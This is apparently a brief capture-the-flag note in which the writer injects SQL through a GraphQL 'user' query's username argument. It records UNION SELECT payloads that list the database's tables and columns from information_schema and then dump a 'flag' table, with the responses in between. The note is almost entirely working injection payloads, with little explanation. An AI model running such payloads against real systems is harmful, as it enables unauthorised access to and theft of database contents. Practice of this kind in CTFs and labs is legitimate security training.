{ user(username: "x' UNION SELECT 1,2,GROUP_CONCAT(table_name),4,5,6 FROM information_schema.tables WHERE table_schema=database()-- -") { username } }
this gave me 
flag,secret,post blah blah


flag is what im after so i did
{
  user(username: "x' UNION SELECT 1,2,GROUP_CONCAT(column_name),4,5,6 FROM information_schema.columns WHERE table_schema=database() AND table_name='flag'-- -") {
    username
  }
}

It showed me that 
{
  "data": {
    "user": {
      "username": "id,secret"
    }
  }
}

Then


{
  user(username: "x' UNION SELECT 1,2,GROUP_CONCAT(flag),4,5,6 FROM flag-- -") {
    username
  }
}



